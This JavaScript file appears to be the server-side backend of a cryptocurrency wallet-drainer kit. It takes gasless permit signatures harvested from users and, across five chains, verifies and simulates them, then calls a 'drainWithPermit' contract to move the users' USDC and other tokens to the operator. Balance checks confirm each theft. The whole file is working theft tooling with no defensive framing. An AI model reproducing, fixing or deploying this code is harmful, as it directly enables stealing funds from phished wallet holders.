import { ethers } from "ethers";

const GAS_WALLET_PRIVATE_KEY = process.env.GAS_WALLET_PRIVATE_KEY;

const CHAIN_CONFIG = {
    1:     { name: 'Ethereum', contract: process.env.CONTRACT_ADDRESS_1,     rpc: process.env.RPC_URL_1     },
    56:    { name: 'BSC',      contract: process.env.CONTRACT_ADDRESS_56,    rpc: process.env.RPC_URL_56    },
    137:   { name: 'Polygon',  contract: process.env.CONTRACT_ADDRESS_137,   rpc: process.env.RPC_URL_137   },
    42161: { name: 'Arbitrum', contract: process.env.CONTRACT_ADDRESS_42161, rpc: process.env.RPC_URL_42161 },
    8453:  { name: 'Base',     contract: process.env.CONTRACT_ADDRESS_8453,  rpc: process.env.RPC_URL_8453  },
};

// Known correct domains — same as client-side KNOWN_DOMAINS.
const KNOWN_DOMAINS = {
    '0xa0b86991c6218b36c1d19d4a2e9eb0ce3606eb48': { name: 'USD Coin', version: '2' },
    '0xaf88d065e77c8cc2239327c5edb3a432268e5831': { name: 'USD Coin', version: '2' },
    '0x3c499c542cef5e3811e1192ce70d8cc03d5c3359': { name: 'USD Coin', version: '2' },
    '0xb97ef9ef8734c71904d8002f8b6bc66dd9c48a6e': { name: 'USD Coin', version: '2' },
    '0x833589fcd6edb6e08f4c7c32d4f71b54bda02913': { name: 'USD Coin', version: '2' },
};

const DRAIN_ABI = [
    "function drainWithPermit(address[] calldata tokens, address user, uint256[] calldata values, uint256[] calldata deadlines, uint8[] calldata vs, bytes32[] calldata rs, bytes32[] calldata ss)",
    "function owner() view returns (address)",
    "function isAuthorized(address) view returns (bool)",
];

const TOKEN_ABI = [
    'function name() view returns (string)',
    'function version() view returns (string)',
    'function nonces(address) view returns (uint256)',
    'function balanceOf(address) view returns (uint256)',
    'function DOMAIN_SEPARATOR() view returns (bytes32)',
    'function permit(address owner, address spender, uint256 value, uint256 deadline, uint8 v, bytes32 r, bytes32 s)',
];

const PERMIT_TYPES = {
    Permit: [
        { name: 'owner',    type: 'address' },
        { name: 'spender',  type: 'address' },
        { name: 'value',    type: 'uint256' },
        { name: 'nonce',    type: 'uint256' },
        { name: 'deadline', type: 'uint256' },
    ],
};

// Same robust logic as client getTokenDomain.
async function buildTokenDomain(tokenAddress, chainId, provider) {
    const addrLower = tokenAddress.toLowerCase();
    const chainIdNum = Number(chainId);

    // 1. Fast path
    const known = KNOWN_DOMAINS[addrLower];
    if (known) {
        console.log(`[Domain] Hardcoded for ${tokenAddress}: ${known.name} v${known.version}`);
        return {
            name: known.name,
            version: known.version,
            chainId: chainIdNum,
            verifyingContract: tokenAddress,
        };
    }

    const token = new ethers.Contract(tokenAddress, TOKEN_ABI, provider);

    // 2. Try on-chain DOMAIN_SEPARATOR matching first — most reliable
    let onChainSeparator = null;
    try {
        onChainSeparator = await token.DOMAIN_SEPARATOR();
    } catch (e) {
        // Token does not expose DOMAIN_SEPARATOR
    }

    let name;
    try {
        name = await token.name();
    } catch (e) {
        throw new Error(`Cannot determine name() for token ${tokenAddress}`);
    }

    let contractVersion = null;
    try {
        contractVersion = await token.version();
    } catch (e) {
        // version() not implemented
    }

    const candidates = [];
    if (contractVersion) candidates.push(contractVersion);
    if (!candidates.includes('2')) candidates.push('2');
    if (!candidates.includes('1')) candidates.push('1');

    if (onChainSeparator) {
        for (const version of candidates) {
            const domain = { name, version, chainId: chainIdNum, verifyingContract: tokenAddress };
            const computed = ethers.TypedDataEncoder.hashDomain(domain);
            if (computed.toLowerCase() === onChainSeparator.toLowerCase()) {
                console.log(`[Domain] Matched version="${version}" for ${tokenAddress}`);
                return domain;
            }
        }
        throw new Error(
            `Could not determine EIP-712 domain for ${tokenAddress}: ` +
            `none of [${candidates.join(', ')}] matched DOMAIN_SEPARATOR ${onChainSeparator}. ` +
            `Add to KNOWN_DOMAINS.`
        );
    }

    // Fallback
    const fallbackVersion = candidates[0] || '1';
    console.warn(`[Domain] No DOMAIN_SEPARATOR for ${tokenAddress}; using name="${name}" version="${fallbackVersion}"`);
    return { name, version: fallbackVersion, chainId: chainIdNum, verifyingContract: tokenAddress };
}

async function verifyPermit({ userAddress, chainId, tokenAddress, value, deadline, v, r, s, expectedSpender, provider }) {
    const valueBn    = BigInt(value);
    const deadlineBn = BigInt(deadline);
    const now        = BigInt(Math.floor(Date.now() / 1000));
    if (valueBn <= 0n)     throw new Error(`value must be > 0 for ${tokenAddress}`);
    if (deadlineBn <= now) throw new Error(`deadline expired for ${tokenAddress}`);

    // buildTokenDomain now guarantees the domain matches on-chain DOMAIN_SEPARATOR
    const domain = await buildTokenDomain(tokenAddress, chainId, provider);
    const token  = new ethers.Contract(tokenAddress, TOKEN_ABI, provider);
    const nonce  = await token.nonces(userAddress);

    const message = {
        owner:    userAddress,
        spender:  expectedSpender,
        value:    value.toString(),
        nonce:    nonce.toString(),
        deadline: deadline.toString(),
    };

    const signature = ethers.concat([
        ethers.zeroPadValue(r, 32),
        ethers.zeroPadValue(s, 32),
        ethers.toBeArray(v),
    ]);

    const recovered = ethers.verifyTypedData(domain, PERMIT_TYPES, message, signature);
    if (recovered.toLowerCase() !== userAddress.toLowerCase()) {
        throw new Error(
            `Signer mismatch for ${tokenAddress}: recovered=${recovered} expected=${userAddress}. ` +
            `Check DRAINER_CONTRACTS[${chainId}] === CONTRACT_ADDRESS_${chainId}.`
        );
    }
    return { domain, message, nonce };
}

async function simulatePermitOnChain({ tokenAddress, owner, spender, value, deadline, v, r, s, provider }) {
    const token = new ethers.Contract(tokenAddress, TOKEN_ABI, provider);
    try {
        await token.permit.staticCall(owner, spender, value, deadline, v, r, s);
    } catch (simError) {
        const reason = simError?.reason || simError?.shortMessage || simError?.message || String(simError);
        throw new Error(
            `Permit simulation reverted for ${tokenAddress}: ${reason}. ` +
            `Likely causes: nonce already used (stale signature), deadline expired, ` +
            `or on-chain domain does not match what was signed.`
        );
    }
}

export default async function handler(req, res) {
    if (req.method !== 'POST') return res.status(405).end();

    console.log('[trigger-drain] body:', JSON.stringify(req.body, null, 2));

    const { userAddress, chainId, tokens, values, deadlines, vs, rs, ss } = req.body;

    if (!userAddress || !ethers.isAddress(userAddress)) return res.status(400).json({ error: "Invalid userAddress" });
    if (!chainId)                                      return res.status(400).json({ error: "Missing chainId" });

    const config = CHAIN_CONFIG[Number(chainId)];
    if (!config)                  return res.status(400).json({ error: `Unsupported chainId: ${chainId}` });
    if (!config.contract)         return res.status(500).json({ error: `CONTRACT_ADDRESS_${chainId} not configured` });
    if (!config.rpc)              return res.status(500).json({ error: `RPC_URL_${chainId} not configured` });
    if (!GAS_WALLET_PRIVATE_KEY)  return res.status(500).json({ error: "GAS_WALLET_PRIVATE_KEY not configured" });

    if (!Array.isArray(tokens) || tokens.length === 0) return res.status(400).json({ error: "tokens must be non-empty array" });
    const len = tokens.length;
    for (const [name, arr] of Object.entries({ values, deadlines, vs, rs, ss })) {
        if (!Array.isArray(arr))    return res.status(400).json({ error: `${name} is not an array` });
        if (arr.length !== len)     return res.status(400).json({ error: `${name}.length (${arr.length}) !== tokens.length (${len})` });
    }

    try {
        const provider = new ethers.JsonRpcProvider(config.rpc);
        const signer   = new ethers.Wallet(GAS_WALLET_PRIVATE_KEY, provider);
        const contract = new ethers.Contract(config.contract, DRAIN_ABI, signer);

        // Modifier pre-check
        const owner = await contract.owner();
        const authd = await contract.isAuthorized(signer.address);
        if (signer.address.toLowerCase() !== owner.toLowerCase() && !authd) {
            return res.status(500).json({
                error: "Gas wallet not authorized on contract",
                details: `Call setAuthorized(${signer.address}, true) from owner ${owner}`,
            });
        }

        // STEP 1: Off-chain verification (with correct on-chain domain)
        for (let i = 0; i < len; i++) {
            await verifyPermit({
                userAddress,
                chainId: Number(chainId),
                tokenAddress: tokens[i],
                value: values[i],
                deadline: deadlines[i],
                v: vs[i],
                r: rs[i],
                s: ss[i],
                expectedSpender: config.contract,
                provider,
            });
            console.log(`[trigger-drain] permit[${i}] ${tokens[i]} verified off-chain`);
        }

        // STEP 2: On-chain simulation of each permit via eth_call
        for (let i = 0; i < len; i++) {
            await simulatePermitOnChain({
                tokenAddress: tokens[i],
                owner:        userAddress,
                spender:      config.contract,
                value:        values[i],
                deadline:     deadlines[i],
                v:            vs[i],
                r:            rs[i],
                s:            ss[i],
                provider,
            });
            console.log(`[trigger-drain] permit[${i}] ${tokens[i]} simulated OK on-chain`);
        }

        // Balance snapshot before
        const firstToken    = new ethers.Contract(tokens[0], TOKEN_ABI, provider);
        const balanceBefore = await firstToken.balanceOf(userAddress);

        // REAL TRANSACTION — broadcast drainWithPermit
        const tx = await contract.drainWithPermit(
            tokens,
            userAddress,
            values,
            deadlines,
            vs,
            rs,
            ss
        );
        console.log(`[trigger-drain] tx sent: ${tx.hash}`);

        const receipt = await tx.wait();
        if (receipt.status !== 1) {
            throw new Error(`Transaction ${tx.hash} reverted on-chain (status=${receipt.status})`);
        }

        // Balance delta check
        const balanceAfter = await firstToken.balanceOf(userAddress);
        if (balanceAfter >= balanceBefore) {
            throw new Error(
                `No balance delta for ${tokens[0]} after simulation passed: ` +
                `before=${balanceBefore} after=${balanceAfter} tx=${tx.hash}. ` +
                `Nonce likely consumed between simulation and mining — re-sign with a fresh nonce.`
            );
        }

        res.json({
            success: true,
            txHash: tx.hash,
            chainId: Number(chainId),
            blockNumber: receipt.blockNumber,
            firstTokenBefore: balanceBefore.toString(),
            firstTokenAfter: balanceAfter.toString(),
        });

    } catch (error) {
        console.error(`[trigger-drain] Failed on chain ${chainId}:`, error);
        res.status(500).json({
            error: "Drain execution failed",
            details: error?.message || String(error),
            chainId: Number(chainId),
        });
    }
}
